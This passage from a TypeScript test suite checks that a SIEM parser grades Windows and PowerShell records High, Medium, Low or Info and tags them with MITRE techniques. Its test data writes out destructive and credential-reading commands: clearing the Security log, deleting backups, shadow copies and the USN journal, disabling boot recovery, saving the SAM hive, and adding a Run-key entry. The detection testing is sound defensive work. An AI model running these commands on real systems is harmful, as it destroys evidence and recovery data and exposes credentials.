    const e = parseSiemExport(elastic(sec(5156, data))).events[0];
    expect(e.canonical?.network?.source).toEqual({ address: "10.0.0.5", provenance: "edge-observed" });
    expect(e.canonical?.network?.destination).toEqual({ address: "10.0.0.6", port: 445 });
    expect(prov(e)["network.source.address"]?.rawFields).toEqual(["EventData.SourceAddress"]);
    expect(prov(e)["network.destination.address"]?.rawFields).toEqual(["EventData.DestAddress"]);
  });
});

describe("log clearing, backup deletion and journal deletion with the .exe name (#4193)", () => {
  const SYS = "C:\\Windows\\System32\\";
  const ACTS: [exe: string, args: string, technique: string][] = [
    ["wevtutil.exe", "cl Security", "T1070.001"],
    ["wbadmin.exe", "delete backup -keepVersions:0 -quiet", "T1490"],
    ["fsutil.exe", "usn deletejournal /d C:", "T1070"],
  ];
  const sysmon1 = (image: string, commandLine: string) => ({
    "@timestamp": "2026-06-01T12:00:00Z",
    log_name: "Microsoft-Windows-Sysmon/Operational",
    computer_name: "ws01.example.test",
    event_id: 1,
    event_data: { Image: image, CommandLine: commandLine, ParentImage: `${SYS}cmd.exe` },
  });
  const sec4688 = (image: string, commandLine: string) => ({
    "@timestamp": "2026-06-01T12:00:00Z",
    log_name: "Security",
    computer_name: "ws01.example.test",
    event_id: 4688,
    event_data: { NewProcessName: image, CommandLine: commandLine, ParentProcessName: `${SYS}cmd.exe` },
  });

  it.each(ACTS)("grades `%s %s` High with %s in Sysmon 1 and Security 4688", (exe, args, id) => {
    for (const record of [sysmon1, sec4688])
      for (const cmd of [`${exe} ${args}`, `"${SYS}${exe}" ${args}`]) {
        const e = parseSiemExport(elastic(record(SYS + exe, cmd))).events[0];
        expect(e.severity, cmd).toBe("High");
        expect(e.mitreTechniques, cmd).toContain(id);
        expect(e.mitreTechniques, cmd).not.toContain("T1003");
      }
  });

  it.each([
    ["net.exe", "stop MSSQLSERVER"],
    ["cmdkey.exe", "/list"],
    [
      "reg.exe",
      "add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d C:\\Tools\\a.exe /f",
    ],
  ])("grades `%s %s` Medium in Sysmon 1 and Security 4688, as the bare name is (#4203)", (exe, args) => {
    for (const record of [sysmon1, sec4688])
      for (const name of [exe.replace(".exe", ""), exe, `"${SYS}${exe}"`]) {
        const cmd = `${name} ${args}`;
        expect(parseSiemExport(elastic(record(SYS + exe, cmd))).events[0].severity, cmd).toBe("Medium");
      }
  });

  it("grades log clearing called by a single-quoted path in a script block High (#4203)", () => {
    const e = parseSiemExport(
      elastic({
        "@timestamp": "2026-06-01T12:00:00Z",
        log_name: "Microsoft-Windows-PowerShell/Operational",
        computer_name: "ws01.example.test",
        event_id: 4104,
        event_data: { ScriptBlockText: `& '${SYS}wevtutil.exe' cl Security` },
      }),
    ).events[0];
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toContain("T1070.001");
    expect(e.mitreTechniques).not.toContain("T1003");
  });
});

describe("other ways to write a Windows command (#4213)", () => {
  const SYS = "C:\\Windows\\System32\\";
  const script = (text: string) =>
    parseSiemExport(
      elastic({
        "@timestamp": "2026-06-01T12:00:00Z",
        log_name: "Microsoft-Windows-PowerShell/Operational",
        computer_name: "ws01.example.test",
        event_id: 4104,
        event_data: { ScriptBlockText: text },
      }),
    ).events[0];

  it("labels a discovery command started by its quoted path, and keeps it Low", () => {
    for (const cmd of ["net view", "net.exe view", `"${SYS}net.exe" view`, `${SYS}net1 view`]) {
      const e = parseSiemExport(
        elastic({
          "@timestamp": "2026-06-01T12:00:00Z",
          log_name: "Microsoft-Windows-Sysmon/Operational",
          computer_name: "ws01.example.test",
          event_id: 1,
          event_data: { Image: `${SYS}net.exe`, CommandLine: cmd, ParentImage: `${SYS}cmd.exe` },
        }),
      ).events[0];
      expect(e.severity, cmd).toBe("Low");
      expect(e.mitreTechniques, cmd).toContain("T1018");
    }
  });

  it.each([
    ["wevtutil.exe", ["cl", "Security"], "T1070.001"],
    ["wbadmin.exe", ["delete", "backup"], "T1490"],
    ["fsutil.exe", ["usn", "deletejournal", "/d", "C:"], "T1070"],
    ["vssadmin.exe", ["delete", "shadows", "/all"], "T1490"],
    ["bcdedit.exe", ["/set", "{default}", "recoveryenabled", "no"], "T1490"],
  ])("grades %s %j through Start-Process in a script block High with %s", (exe, words, id) => {
    for (const list of [`'${words.join(" ")}'`, words.map((w) => `'${w}'`).join(",")]) {
      const e = script(`Start-Process ${exe} -Wait -ArgumentList ${list}`);
      expect(e.severity, list).toBe("High");
      expect(e.mitreTechniques, list).toContain(id);
      expect(e.mitreTechniques, list).not.toContain("T1003");
    }
  });

  it("leaves the ordinary uses in a script block at Info", () => {
    for (const text of [
      "Start-Process wevtutil.exe -ArgumentList 'qe Security'",
      "Start-Process wbadmin.exe -ArgumentList 'start','backup'",
      "Start-Process fsutil.exe -ArgumentList 'usn','queryjournal','C:'",
      "Start-Process vssadmin.exe -ArgumentList 'list','shadows'",
      "wevtutil gl Security -a 'cl'",
    ])
      expect(script(text).severity, text).toBe("Info");
  });
});

// A command started through Start-Process gets the grade and label of the plain command (#4226).
describe("Start-Process in Windows records (#4226)", () => {
  const record = (channel: string, event_id: number, event_data: Record<string, string>) =>
    parseSiemExport(
      elastic({
        "@timestamp": "2026-06-01T12:00:00Z",
        log_name: channel,
        computer_name: "ws01.example.test",
        event_id,
        event_data,
      }),
    ).events[0];
  const script = (text: string) =>
    record("Microsoft-Windows-PowerShell/Operational", 4104, { ScriptBlockText: text });

  it.each([
    ["wbadmin", ["delete", "catalog", "-quiet"], "T1490"],
    ["wbadmin", ["delete", "systemstatebackup"], "T1490"],
    ["bcdedit", ["/set", "bootstatuspolicy", "ignoreallfailures"], "T1490"],
    ["wmic", ["shadowcopy", "delete"], "T1490"],
    ["vssadmin", ["resize", "shadowstorage", "/maxsize=401MB"], "T1490"],
    ["wevtutil", ["cl", "Security"], "T1070.001"],
    ["reg", ["save", "HKLM\\SAM", "C:\\Temp\\s.hiv"], "T1003.002"],
  ])("grades %s %j High with %s in every argument form", (prog, words, id) => {
    const quoted = words.map((w) => `'${w}'`);
    for (const text of [
      `Start-Process ${prog} -ArgumentList ${quoted.join(",")}`,
      `Start-Process ${prog}.exe -ArgumentList ${words.join(",")}`,
      `Start-Process ${prog} \`\r\n  -ArgumentList '${words.join(" ")}'`,
      `Start-Process -ArgumentList '${words.join(" ")}' -FilePath ${prog}.exe`,
    ]) {
      const e = script(text);
      expect(e.severity, text).toBe("High");
      expect(e.mitreTechniques, text).toContain(id);
      expect(e.mitreTechniques, text).not.toContain("T1003");
    }
  });

  it.each([
    "Start-Process net -ArgumentList 'stop','MSSQLSERVER'",
    "Start-Process cmdkey -ArgumentList '/list'",
    "Start-Process reg -ArgumentList 'add','HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run','/v','App'",
  ])("grades `%s` Medium", (text) => {
    expect(script(text).severity).toBe("Medium");
  });

  it("labels a discovery command and leaves it at Info", () => {
    const e = script("Start-Process net -ArgumentList 'view' -NoNewWindow");
    expect(e.severity).toBe("Info");
    expect(e.mitreTechniques).toContain("T1018");
  });

  it.each([
    "Start-Process net -ArgumentList 'stop','spooler'",
    "Start-Process reg -ArgumentList 'query','HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'",
    "Start-Process msiexec -ArgumentList '/i','C:\\Temp\\app.msi','/quiet' -Wait",
    "Start-Process $setup -ArgumentList '/quiet'",
  ])("leaves `%s` at Info", (text) => {
    expect(script(text).severity).toBe("Info");
  });

  it("grades the PowerShell process that holds the command High", () => {
    const image = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
    for (const [inner, id] of [
      ['Start-Process wevtutil -ArgumentList \\"cl Security\\"', "T1070.001"],
      ['Start-Process wbadmin -ArgumentList \\"delete backup\\"', "T1490"],
      ["Start-Process wbadmin -ArgumentList delete,catalog,-quiet", "T1490"],
    ]) {
      const e = record("Microsoft-Windows-Sysmon/Operational", 1, {
        Image: image,
        CommandLine: `powershell.exe -Command "${inner}"`,
        ParentImage: "C:\\Windows\\explorer.exe",
      });
      expect(e.severity, inner).toBe("High");
      expect(e.mitreTechniques, inner).toContain(id);
      expect(e.mitreTechniques, inner).not.toContain("T1003");
    }
  });
});
